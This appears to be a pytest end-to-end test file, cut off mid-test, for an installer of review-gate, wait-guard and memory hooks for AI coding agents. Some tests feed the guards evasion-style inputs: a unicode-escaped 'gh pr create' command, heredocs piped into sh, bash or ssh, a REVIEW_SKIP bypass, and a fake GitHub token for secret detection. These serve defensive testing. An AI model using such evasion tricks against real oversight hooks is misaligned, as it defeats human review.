"""End-to-end tests for factorio-travel-setup in isolated temp HOME directories."""
from __future__ import annotations

import importlib.machinery
import importlib.util
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
from pathlib import Path

import pytest

NL = chr(10)
EM_DASH = chr(0x2014)
REPO = Path(__file__).resolve().parent.parent
_REAL_HOME = Path(os.environ.get("HOME") or os.path.expanduser("~")).resolve()


_HOST_KEYS = (
    "DBUS_SESSION_BUS_ADDRESS", "ORCA_CLI_COMMAND", "ORCA_PANE_KEY",
    "ORCA_AGENT_PANE", "ORCA_TERMINAL_HANDLE", "ORCA_TASK_ID", "ORCA_DISPATCH_ID",
)


def _ensure_fast_host_stubs(base: Path) -> Path:
    stubs = base / ".wb-fast-host-stubs"
    if stubs.is_dir():
        return stubs
    stage = Path(tempfile.mkdtemp(dir=base, prefix=".wb-stubs-stage-"))
    try:
        for tool in ("orca", "orca-ide"):
            _stub(stage / tool, """#!/bin/sh
case "$1" in
    --help) echo 'orca worktree agent-context' ;;
    --version) echo '1.4.312' ;;
    skills) exit 0 ;;
    *) echo '{"ok":true,"result":{"worktrees":[]}}' ;;
esac
""")
        _stub(stage / "systemctl", """#!/bin/sh
if [ -n "$WB_TEST_SYSTEMCTL_LOG" ]; then
    echo "$@" >> "$WB_TEST_SYSTEMCTL_LOG"
fi
exit 0
""")
        for tool in ("codex", "blender", "nvidia-smi"):
            _stub(stage / tool, "#!/bin/sh\nexit 0\n")
        os.replace(stage, stubs)
    except OSError:
        shutil.rmtree(stage, ignore_errors=True)
        if not stubs.is_dir():
            raise
    return stubs


def _isolated_paths(root: Path) -> dict:
    runtime = root / ".runtime"
    runtime.mkdir(mode=0o700, parents=True, exist_ok=True)
    runtime.chmod(0o700)
    stubs = _ensure_fast_host_stubs(root)
    rest = [
        entry for entry in os.get_exec_path()
        if entry and "linux-orca-cli-shim" not in entry
        and Path(entry).resolve() != _REAL_HOME / ".local/bin"
    ]
    paths = [str(root / ".local/bin"), str(stubs), *rest]
    return {"PATH": os.pathsep.join(dict.fromkeys(paths)), "XDG_RUNTIME_DIR": str(runtime)}


@pytest.fixture(autouse=True)
def _isolate_in_process_tools(monkeypatch, tmp_path):
    for key in (*_HOST_KEYS, "WB_CLEAN_SKIP_USER_CACHES"):
        monkeypatch.delenv(key, raising=False)
    for key, value in _isolated_paths(tmp_path).items():
        monkeypatch.setenv(key, value)


def _ec(home: Path) -> dict:
    return _env(home, {"CODEX_HOME": str(home / ".codex")})


def _env(tmp_path: Path, extra: dict | None = None) -> dict:
    env = dict(os.environ)
    env["HOME"] = str(tmp_path)
    env["XDG_DATA_HOME"] = str(tmp_path / ".local" / "share")
    env.update(_isolated_paths(tmp_path))
    for k in (
        *_HOST_KEYS, "WB_CLEAN_SKIP_USER_CACHES", "AGY_DISABLE_AUTO_MEMORY",
        "XDG_CONFIG_HOME", "XDG_CACHE_HOME",
        "FACTORIO_WB_CONFIG", "FACTORIO_WB_STATE", "FACTORIO_WB_MEMORY_DIR", "WB_ALLOW_UNTAGGED_MEMORIES",
        "GEMINI_CLI", "GEMINI_CLI_HOME", "VAULT_DIR",
        "CLAUDE_CODE_DISABLE_AUTO_MEMORY", "CODEX_DISABLE_AUTO_MEMORY", "GEMINI_CLI_DISABLE_AUTO_MEMORY",
        "WB_HEADLESS", "CLAUDECODE", "CLAUDE_CODE_ENTRYPOINT",
        "CODEX_HOME", "CODEX_THREAD_ID", "CODEX_SESSION_ID", "CODEX_SANDBOX", "CODEX_CI",
        "WB_EXTRA_REPO_ROOTS", "WB_SIMULATE_INSTALL_FAIL", "WB_SIMULATE_CHECK_FAIL",
        "WB_SIMULATE_WRITE_FAIL", "WB_SIMULATE_HOOK_WRITE_FAIL",
    ):
        env.pop(k, None)
    for k in list(env):
        if k.startswith("GIT_"):
            env.pop(k, None)
    if extra:
        env.update(extra)
    return env


import contextlib as _ctxlib

@_ctxlib.contextmanager
def _inproc_env(env_dict: dict, extra: dict | None = None):
    saved = dict(os.environ)
    merged = dict(env_dict)
    if extra:
        merged.update(extra)
    os.environ.clear()
    os.environ.update(merged)
    try:
        yield merged
    finally:
        os.environ.clear()
        os.environ.update(saved)


AGY_STUB = NL.join([
    "#!/usr/bin/env python3",
    "import json, os, sys",
    "args = sys.argv[1:]",
    "log = os.environ.get('AGY_STUB_LOG')",
    "if log:",
    "    tmp = f'{log}.{os.getpid()}.tmp'",
    "    open(tmp, 'w').write(json.dumps(args))",
    "    os.replace(tmp, log)",
    "line = sys.stdin.readline()",
    "evt = json.loads(line)",
    "assert evt['event'] == 'user' and evt['message']['content'], evt",
    "status = os.environ.get('AGY_STUB_STATUS', 'SUCCESS')",
    "print(json.dumps({'event': 'init', 'conversation_id': 'c1', 'init': {}}))",
    "print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': status,",
    "    'response': 'Verdict: OK' + chr(10) if status == 'SUCCESS' else '', 'error': '' if status == 'SUCCESS' else 'quota exceeded'}}))",
    "",
])


def _stub(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    path.chmod(path.stat().st_mode | stat.S_IXUSR)


def _load_script(name: str, path: Path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    spec = importlib.util.spec_from_loader(name, loader)
    assert spec is not None
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


def test_shell_scripts_syntax():
    bash_scripts = [
        REPO / "bootstrap-ubuntu.sh",
        REPO / "install.sh",
        REPO / "bin" / "factorio-fetch-headless",
        REPO / "bin" / "blender-gpu-check",
        REPO / "bin" / "orca-install-ubuntu",
        REPO / "bin" / "lab",
        REPO / "hooks" / "daily-log-stop.sh",
    ]
    for s in bash_scripts:
        r = subprocess.run(["bash", "-n", str(s)], capture_output=True, text=True)
        assert r.returncode == 0, f"bash -n failed for {s}: {r.stderr}"

    # Guard against accidental stripped line-continuation backslashes on apt-get install
    bs = (REPO / "bootstrap-ubuntu.sh").read_text(encoding="utf-8")
    for ln in bs.splitlines():
        assert not ln.strip().endswith("apt-get install -y -qq"), f"empty apt-get install line: {ln}"

    sh_scripts = [
        REPO / "hooks" / "review-gate.sh",
        REPO / "hooks" / "wait-guard.sh",
        REPO / "hooks" / "helper-hint.sh",
    ]
    for s in sh_scripts:
        r = subprocess.run(["sh", "-n", str(s)], capture_output=True, text=True)
        assert r.returncode == 0, f"sh -n failed for {s}: {r.stderr}"


def test_all_python_files_compile():
    import py_compile
    for p in sorted(REPO.rglob("*")):
        if not p.is_file() or any(x in p.parts for x in (".git", "__pycache__", ".pytest_cache")):
            continue
        if p.suffix == ".py" or (p.parent.name in ("bin", "hooks") and p.read_bytes().startswith(b"#!/usr/bin/env python3")):
            py_compile.compile(str(p), doraise=True)


def test_install_check_uninstall_preserves_user_config_and_upgrades_hooks(tmp_path: Path):
    env = _env(tmp_path)
    (tmp_path / ".claude").mkdir()
    (tmp_path / ".claude" / "CLAUDE.md").write_text("# My personal notes" + NL, encoding="utf-8")
    hooks_dir = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    # Simulate a legacy install with .py hook entries alongside user's own hook
    (tmp_path / ".claude" / "settings.json").write_text(
        json.dumps({
            "customKey": True,
            "hooks": {
                "PreToolUse": [
                    {"matcher": "Edit", "hooks": [{"type": "command", "command": "echo hi"}]},
                    {"matcher": "Bash", "hooks": [{"type": "command", "command": str(hooks_dir / "review-gate.py")}]},
                ]
            },
        }),
        encoding="utf-8",
    )
    iso_codex = tmp_path / "iso-codex"
    iso_codex.mkdir(parents=True)
    (iso_codex / "AGENTS.md").write_text("# Codex user notes" + NL, encoding="utf-8")
    (iso_codex / "hooks.json").write_text(
        json.dumps({
            "hooks": {
                "PreToolUse": [
                    {"matcher": "apply_patch", "hooks": [{"type": "command", "command": "echo user-codex"}]},
                ]
            },
        }),
        encoding="utf-8",
    )
    env["CODEX_HOME"] = str(iso_codex)
    agy_cfg = tmp_path / ".gemini" / "config"
    agy_cfg.mkdir(parents=True)
    (agy_cfg / "hooks.json").write_text(
        json.dumps({"my-lint": {"PostToolUse": [{"matcher": "write_file", "hooks": [{"command": "echo lint"}]}]}}),
        encoding="utf-8",
    )
    (tmp_path / ".gemini" / "GEMINI.md").write_text("# Agy user notes" + NL, encoding="utf-8")

    r = subprocess.run(
        [str(REPO / "install.sh"), "--harnesses", "antigravity,codex,claude"], env=env, capture_output=True, text=True,
    )
    assert r.returncode == 0, r.stdout + r.stderr
    assert "/hooks" in r.stdout

    # Antigravity: rules block in ~/.gemini/GEMINI.md, named hooks in ~/.gemini/config/hooks.json, user hook kept
    assert "<!-- factorio-workbench: begin -->" in (tmp_path / ".gemini" / "GEMINI.md").read_text(encoding="utf-8")
    a_inst = json.loads((agy_cfg / "hooks.json").read_text(encoding="utf-8"))
    assert "my-lint" in a_inst
    rg = a_inst["factorio-workbench-review-gate"]["PreToolUse"][0]
    assert rg["matcher"] == "run_command"
    assert rg["hooks"][0]["command"] == f"WB_HOOK_ADAPTER=antigravity {hooks_dir / 'review-gate.sh'}"
    assert a_inst["factorio-workbench-daily-log"]["Stop"][0]["command"].endswith("daily-log-stop.sh")
    assert a_inst["factorio-workbench-memory-prompt"]["PreInvocation"][0]["type"] == "command"

    assert (tmp_path / ".local" / "bin" / "cross-review").is_file()
    assert (tmp_path / ".local" / "bin" / "vault-log").is_file()
    assert (tmp_path / ".local" / "bin" / "vault-sync").is_file()
    assert (tmp_path / ".local" / "bin" / "wb-status").is_file()
    assert (tmp_path / ".local" / "bin" / "orca-install-ubuntu").is_file()
    assert (tmp_path / ".local" / "bin" / "wt").is_file()
    assert (tmp_path / ".claude" / "skills" / "factorio-2-1-dev" / "SKILL.md").is_file()
    assert (tmp_path / ".claude" / "skills" / "voice-refresh" / "SKILL.md").is_file()
    assert (tmp_path / ".agents" / "skills" / "cross-review" / "SKILL.md").is_file()
    assert (tmp_path / ".agents" / "skills" / "voice-refresh" / "SKILL.md").is_file()
    assert (tmp_path / "vault" / "Open Threads.md").is_file()
    assert (tmp_path / "vault" / "Projects" / "Voice Profile.md").is_file()

    # Legacy .py hook replaced with fast-path .sh wrapper in Claude
    s_inst = json.loads((tmp_path / ".claude" / "settings.json").read_text(encoding="utf-8"))
    pre_cmds = [h["command"] for g in s_inst["hooks"]["PreToolUse"] for h in g["hooks"]]
    assert str(hooks_dir / "review-gate.sh") in pre_cmds
    assert str(hooks_dir / "review-gate.py") not in pre_cmds
    assert str(hooks_dir / "wait-guard.sh") in pre_cmds
    assert str(hooks_dir / "helper-hint.sh") in pre_cmds

    # Codex AGENTS.md block and hooks.json entries installed alongside user's hook
    assert "<!-- factorio-workbench: begin -->" in (iso_codex / "AGENTS.md").read_text(encoding="utf-8")
    c_inst = json.loads((iso_codex / "hooks.json").read_text(encoding="utf-8"))
    c_pre = [h["command"] for g in c_inst["hooks"]["PreToolUse"] for h in g["hooks"]]
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'review-gate.sh'}" in c_pre
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'wait-guard.sh'}" in c_pre
    assert f"WB_HOOK_ADAPTER=codex {hooks_dir / 'helper-hint.sh'}" in c_pre
    assert "echo user-codex" in c_pre
    assert any(
        h["command"] == str(hooks_dir / "daily-log-stop.sh")
        for g in c_inst["hooks"]["Stop"] for h in g["hooks"]
    )

    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc.returncode == 0, rc.stdout + rc.stderr
    assert "[OK  ] codex-config" in rc.stdout
    assert "[OK  ] antigravity-config" in rc.stdout
    assert "[OK  ] cross-review" in rc.stdout

    # AGENTS.override.md produces a warning in check
    (iso_codex / "AGENTS.override.md").write_text("# override" + NL, encoding="utf-8")
    rc_ov = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[WARN] codex-override" in rc_ov.stdout
    (iso_codex / "AGENTS.override.md").unlink()

    ru = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert ru.returncode == 0, ru.stdout + ru.stderr
    assert not (tmp_path / ".local" / "bin" / "cross-review").exists()
    assert (tmp_path / "vault" / "Projects" / "Voice Profile.md").is_file()
    assert (tmp_path / ".claude" / "CLAUDE.md").read_text(encoding="utf-8").strip() == "# My personal notes"
    assert (iso_codex / "AGENTS.md").read_text(encoding="utf-8").strip() == "# Codex user notes"
    assert (tmp_path / ".gemini" / "GEMINI.md").read_text(encoding="utf-8").strip() == "# Agy user notes"
    assert list(json.loads((agy_cfg / "hooks.json").read_text(encoding="utf-8"))) == ["my-lint"]
    s = json.loads((tmp_path / ".claude" / "settings.json").read_text(encoding="utf-8"))
    assert s["customKey"] is True
    assert len(s["hooks"]["PreToolUse"]) == 1
    cs = json.loads((iso_codex / "hooks.json").read_text(encoding="utf-8"))
    assert len(cs["hooks"]["PreToolUse"]) == 1
    assert cs["hooks"]["PreToolUse"][0]["hooks"][0]["command"] == "echo user-codex"
    assert "Stop" not in cs["hooks"]
    assert (tmp_path / "vault" / "Open Threads.md").is_file()


def test_vault_log_recall_and_offline_sync(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)

    vault = tmp_path / "vault"
    bare = tmp_path / "vault-remote.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(bare)], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "init", "-q", "-b", "main"], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.email", "t@example.com"], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.name", "T"], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "remote", "add", "origin", str(bare)], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "add", "-A"], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "commit", "-q", "-m", "seed"], env=env, check=True)
    subprocess.run(["git", "-C", str(vault), "push", "-q", "-u", "origin", "main"], env=env, check=True)

    proj = vault / "Projects" / "First Bloom.md"
    proj.write_text(
        NL.join([
            "# First Bloom",
            "",
            "**Status (2026-12-10):** Act 1 spike green.",
            "",
            "## Next session (start here) (2026-12-10)",
            "",
            "- Build reef growth tests",
            "",
        ]),
        encoding="utf-8",
    )
    (vault / "Open Threads.md").write_text(
        NL.join([
            "# Open Threads",
            "",
            "## factorio",
            "- [ ] Calibrate First Bloom shadow alpha ([[2026-12-15]])",
            "",
        ]),
        encoding="utf-8",
    )

    bad = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-log"), "First Bloom", "factorio"],
        input=f"- bad {EM_DASH} dash" + NL, env=env, capture_output=True, text=True,
    )
    assert bad.returncode == 2

    ok = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-log"), "First Bloom", "factorio [[First Bloom]]"],
        input="- Added reef growth unit test" + NL, env=env, capture_output=True, text=True,
    )
    assert ok.returncode == 0, ok.stderr

    rec = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "vault-recall"), "First Bloom"],
        env=env, capture_output=True, text=True,
    )
    assert rec.returncode == 0, rec.stderr
    assert "Act 1 spike green" in rec.stdout
    assert "Added reef growth unit test" in rec.stdout
    assert "Calibrate First Bloom shadow alpha" in rec.stdout

    # Offline commit (--no-push), then later sync pushes even though working tree is now clean
    vs = str(tmp_path / ".local" / "bin" / "vault-sync")
    r_off = subprocess.run([vs, "--no-push"], env=env, capture_output=True, text=True)
    assert r_off.returncode == 0, r_off.stderr
    assert "committed" in r_off.stdout

    r_on = subprocess.run([vs], env=env, capture_output=True, text=True)
    assert r_on.returncode == 0, r_on.stderr
    assert "pushed" in r_on.stdout

    # Remote now has the commit
    rem_log = subprocess.run(["git", "-C", str(bare), "log", "--oneline"], env=env, capture_output=True, text=True)
    assert "vault backup" in rem_log.stdout


def test_memory_inject_claude_and_gemini(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    mem_dir = tmp_path / "mem"
    mem_dir.mkdir()
    env["FACTORIO_WB_MEMORY_DIR"] = str(mem_dir)
    env["WB_ALLOW_UNTAGGED_MEMORIES"] = "1"
    hook = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "memory-inject.py")

    # Empty memory dir should fast-exit without creating sqlite cache
    p0 = json.dumps({"hook_event_name": "UserPromptSubmit", "session_id": "s0", "prompt": "configure blender gpu"})
    r0 = subprocess.run([hook], input=p0, env=env, capture_output=True, text=True)
    assert r0.returncode == 0 and r0.stdout == ""
    assert not (tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "memory-inject" / "fts-cache.sqlite").exists()

    (mem_dir / "feedback_blender_gpu.md").write_text(
        NL.join([
            "---",
            "name: Blender GPU fallback",
            "description: Never hardcode METAL on Ubuntu",
            "type: feedback",
            "metadata:",
            r'  triggers: "blender\s+-b"',
            "---",
            "Use OPTIX/CUDA/HIP with CPU fallback on Ubuntu.",
            "",
        ]),
        encoding="utf-8",
    )

    p1 = json.dumps({"hook_event_name": "UserPromptSubmit", "session_id": "s1", "prompt": "configure blender gpu cycles on ubuntu"})
    r1 = subprocess.run([hook], input=p1, env=env, capture_output=True, text=True)
    assert r1.returncode == 0
    out1 = json.loads(r1.stdout)
    assert "OPTIX/CUDA/HIP" in out1["hookSpecificOutput"]["additionalContext"]

    r2 = subprocess.run([hook], input=p1, env=env, capture_output=True, text=True)
    assert r2.stdout == ""

    g_env = dict(env, WB_HOOK_ADAPTER="gemini")
    p3 = json.dumps({
        "hook_event_name": "AfterTool",
        "session_id": "s2",
        "tool_name": "run_shell_command",
        "tool_input": {"command": "blender -b -P sprite.py"},
    })
    r3 = subprocess.run([hook], input=p3, env=g_env, capture_output=True, text=True)
    assert r3.returncode == 0
    assert "OPTIX/CUDA/HIP" in json.loads(r3.stdout)["hookSpecificOutput"]["additionalContext"]


def test_wait_guard_heredocs_and_fastpath_wrappers(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    hooks = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    wg = str(hooks / "wait-guard.sh")
    hh = str(hooks / "helper-hint.sh")

    # Fast-path bypass on plain command
    fast = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "git status"}}),
        env=env, capture_output=True, text=True,
    )
    assert fast.returncode == 0 and fast.stdout == ""

    # Blocks foreground sleep >= 20s
    r = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "sleep 30"}}),
        env=env, capture_output=True, text=True,
    )
    assert json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    # Allows sleep/while inside data-only heredoc (writing a script file, even with .sh/.lua extension)
    heredoc_cmd = "cat <<'EOF' > script.sh" + NL + "while true; do sleep 30; done" + NL + "EOF"
    hd = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": heredoc_cmd}}),
        env=env, capture_output=True, text=True,
    )
    assert hd.returncode == 0 and hd.stdout == ""

    # Still DENIES executed heredocs (`bash <<EOF`, `ssh host <<EOF`, and `cat <<EOF | sh`)
    for exec_cmd in (
        "bash <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "ssh box <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "cat <<'EOF' | sh" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "tee >(bash) <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
        "cat > >(sh) <<'EOF'" + NL + "while true; do sleep 30; done" + NL + "EOF",
    ):
        hx = subprocess.run(
            [wg],
            input=json.dumps({"tool_name": "Bash", "tool_input": {"command": exec_cmd}}),
            env=env, capture_output=True, text=True,
        )
        assert json.loads(hx.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny", exec_cmd

    # Allows `while read` over finite input
    wread = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "while IFS= read -r line; do echo $line; done < file.txt"}}),
        env=env, capture_output=True, text=True,
    )
    assert wread.returncode == 0 and wread.stdout == ""

    # Gemini exit 2 block
    rg = subprocess.run(
        [wg],
        input=json.dumps({"tool_name": "run_shell_command", "tool_input": {"command": "while true; do sleep 2; done"}}),
        env=dict(env, WB_HOOK_ADAPTER="gemini"), capture_output=True, text=True,
    )
    assert rg.returncode == 2
    assert "wait-for" in rg.stderr

    # Helper hint fast-path + expanded factorio flags
    h1 = subprocess.run(
        [hh],
        input=json.dumps({"session_id": "hs1", "tool_name": "Bash", "tool_input": {"command": "factorio --scenario2map mod/s1"}}),
        env=env, capture_output=True, text=True,
    )
    assert "factorio-run" in json.loads(h1.stdout)["hookSpecificOutput"]["additionalContext"]
    h2 = subprocess.run(
        [hh],
        input=json.dumps({"session_id": "hs2", "tool_name": "Bash", "tool_input": {"command": "factorio-run factorio --test-scenario mod/s1"}}),
        env=env, capture_output=True, text=True,
    )
    assert h2.stdout == ""


def test_cross_review_routing_secrets_auto_diff_and_gate(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    cr = str(tmp_path / ".local" / "bin" / "cross-review")
    rg = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "review-gate.sh")

    sample = tmp_path / "design.md"
    sample.write_text("# Design" + NL + "Build headless runner." + NL, encoding="utf-8")

    # Fast-path allows plain git command
    plain = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "git status"}}),
        env=env, capture_output=True, text=True,
    )
    assert plain.returncode == 0 and plain.stdout == ""

    # Blocks gh pr create (including unicode-escaped payload)
    blocked = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "gh pr create --title test"}}),
        env=env, capture_output=True, text=True,
    )
    assert json.loads(blocked.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    escaped_payload = r'{"session_id":"rev1","tool_name":"Bash","tool_input":{"command":"\u0067h pr create --title x"}}'
    assert "\\u0067" in escaped_payload
    blocked_esc = subprocess.run([rg], input=escaped_payload, env=env, capture_output=True, text=True)
    assert json.loads(blocked_esc.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    skipped = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": 'REVIEW_SKIP="one-line fix" gh pr create --title test'}}),
        env=env, capture_output=True, text=True,
    )
    assert skipped.stdout == ""

    sec = tmp_path / "bad.txt"
    sec.write_text("token = ghp_" + "A" * 30 + NL, encoding="utf-8")
    rsec = subprocess.run([cr, "--kind", "doc", "--goal", "x", "--file", str(sec), "--dry-run"], env=env, capture_output=True, text=True)
    assert rsec.returncode == 3

    # Test --diff auto + Factorio binary exclusion
    repo = tmp_path / "code" / "mod"
    repo.mkdir(parents=True)
    subprocess.run(["git", "-C", str(repo), "init", "-q", "-b", "main"], env=env, check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.email", "t@example.com"], env=env, check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.name", "T"], env=env, check=True)
    (repo / "control.lua").write_text("local x = 1" + NL, encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "."], env=env, check=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-q", "-m", "init"], env=env, check=True)
    (repo / "control.lua").write_text("local x = 2" + NL, encoding="utf-8")
    (repo / "sprite.blend").write_bytes(b"BLENDER_BINARY_DATA")
    rd_auto = subprocess.run(
        [cr, "--kind", "code", "--goal", "test auto", "--repo", str(repo), "--diff", "auto", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert rd_auto.returncode == 0, rd_auto.stderr
    assert "reviewer=codex" in rd_auto.stdout

    # Default pairing antigravity + codex: Codex sessions get Antigravity, everything else gets Codex
    rd_from_codex = subprocess.run(
        [cr, "--kind", "doc", "--goal", "test", "--file", str(sample), "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="thread-1"), capture_output=True, text=True,
    )
    assert rd_from_codex.returncode == 0 and "reviewer=antigravity" in rd_from_codex.stdout
    rd_from_gemini = subprocess.run(
        [cr, "--kind", "doc", "--goal", "test", "--file", str(sample), "--dry-run"],
        env=dict(env, GEMINI_CLI="1"), capture_output=True, text=True,
    )
    assert rd_from_gemini.returncode == 0 and "reviewer=codex" in rd_from_gemini.stdout
    # pick_reviewer falls back across configured harnesses
    cr_pick = _load_script("cross_review_pick", REPO / "bin" / "cross-review")
    assert cr_pick.pick_reviewer(None, {"CODEX_THREAD_ID": "t"}, {"harnesses": ["claude", "codex"]}) == "claude"
    assert cr_pick.pick_reviewer(None, {}, {"harnesses": ["antigravity", "codex"]}) == "codex"
    assert cr_pick.pick_reviewer(None, {"CLAUDECODE": "1"}, {"harnesses": ["claude", "codex"]}) == "codex"
    assert cr_pick.pick_reviewer("gemini", {}, {"harnesses": ["antigravity", "codex"]}) == "gemini"

    # Test nesting/session env stripping and sandbox flags in reviewer_command
    cr_mod = _load_script("cross_review_mod", REPO / "bin" / "cross-review")
    stub_x = tmp_path / ".local" / "bin" / "codex"
    stub_x.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_x.chmod(stub_x.stat().st_mode | stat.S_IXUSR)
    stub_g = tmp_path / ".local" / "bin" / "gemini"
    stub_g.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_g.chmod(stub_g.stat().st_mode | stat.S_IXUSR)
    stub_c = tmp_path / ".local" / "bin" / "claude"
    stub_c.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'Verdict: OK'" + NL, encoding="utf-8")
    stub_c.chmod(stub_c.stat().st_mode | stat.S_IXUSR)
    _stub(tmp_path / ".local" / "bin" / "agy", AGY_STUB)

    os.environ["CLAUDECODE"] = "1"
    os.environ["CODEX_THREAD_ID"] = "thread-nested"
    try:
        old_path = os.environ["PATH"]
        os.environ["PATH"] = env["PATH"]
        try:
            cmd_c, env_c = cr_mod.reviewer_command("claude", None)
            assert "CLAUDECODE" not in env_c
            assert "CODEX_THREAD_ID" not in env_c
            assert env_c["WB_HEADLESS"] == "1"
            assert "--disable-slash-commands" in cmd_c
            assert "--strict-mcp-config" in cmd_c
            assert cmd_c[cmd_c.index("--setting-sources") + 1] == ""
            cmd_x, env_x = cr_mod.reviewer_command("codex", "o4-mini")
            assert env_x["CODEX_DISABLE_AUTO_MEMORY"] == "1"
            assert "CODEX_THREAD_ID" not in env_x
            assert cmd_x[1] == "exec"
            assert cmd_x[cmd_x.index("--sandbox") + 1] == "read-only"
            assert "--ephemeral" in cmd_x
            assert "--skip-git-repo-check" in cmd_x
            assert "--ignore-user-config" in cmd_x
            assert "--ignore-rules" in cmd_x
            assert "features.shell_tool=false" in cmd_x
            assert "features.unified_exec=false" in cmd_x
            assert cmd_x[cmd_x.index("-m") + 1] == "o4-mini"
            assert cmd_x[-1] == "-"
            cmd_g, _ = cr_mod.reviewer_command("gemini", None)
            assert cmd_g[cmd_g.index("--approval-mode") + 1] == "plan"
            assert cmd_g[cmd_g.index("-e") + 1] == "none" and "--skip-trust" in cmd_g
        finally:
            os.environ["PATH"] = old_path
    finally:
        os.environ.pop("CLAUDECODE", None)
        os.environ.pop("CODEX_THREAD_ID", None)

    rrun = subprocess.run(
        [cr, "--kind", "plan", "--goal", "check", "--file", str(sample)],
        env=dict(env, CLAUDE_SESSION_ID="rev1"), capture_output=True, text=True,
    )
    assert rrun.returncode == 0, rrun.stderr
    assert "Verdict: OK" in rrun.stdout
    last_md = tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "cross-review" / "last-review.md"
    assert last_md.is_file() and "Verdict: OK" in last_md.read_text(encoding="utf-8")

    unblocked = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "rev1", "tool_name": "Bash", "tool_input": {"command": "gh issue create --title test"}}),
        env=env, capture_output=True, text=True,
    )
    assert unblocked.stdout == ""
    other = subprocess.run(
        [rg], input=json.dumps({"session_id": "rev2", "tool_name": "Bash",
                               "tool_input": {"command": "gh " + "issue create"}}),
        env=env, capture_output=True, text=True,
    )
    assert other.returncode == 0 and other.stdout == ""

    pane_env = dict(env, GEMINI_SESSION_ID="inherited", ORCA_PANE_KEY="pane-A", WB_HOOK_ADAPTER="antigravity")
    subprocess.run([cr, "--kind", "plan", "--goal", "check", "--file", str(sample)],
                   env=pane_env, capture_output=True, check=True)
    payload = json.dumps({"hookEventName": "PreToolUse", "conversationId": "conv",
                          "toolCall": {"name": "run_command", "args": {"CommandLine": "gh " + "issue create"}}})
    import hashlib

    for pane in ("pane-A", "pane-B"):
        digest = hashlib.sha256(pane.encode()).hexdigest()[:48]
        marker = last_md.parent / f"pane-{digest}.json"
        assert marker.exists() == (pane == "pane-A")
        gate = subprocess.run([rg], input=payload, env=dict(pane_env, ORCA_PANE_KEY=pane),
                              capture_output=True, text=True, check=True)
        assert gate.stdout == ""


def test_factorio_run_lua_check_traceback_and_timeout(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    frun = tmp_path / ".local" / "bin" / "factorio-run"

    mod_dir = tmp_path / "my-mod"
    mod_dir.mkdir()
    (mod_dir / "control.lua").write_text(
        NL.join([
            "-- comment mentioning global.foo and os.time should be ignored",
            "--[[ multiline comment with os.time() and io.open() ]]",
            "local msg = \"string mentioning os.time() and \\\"escaped\\\" -- global.bar\"",
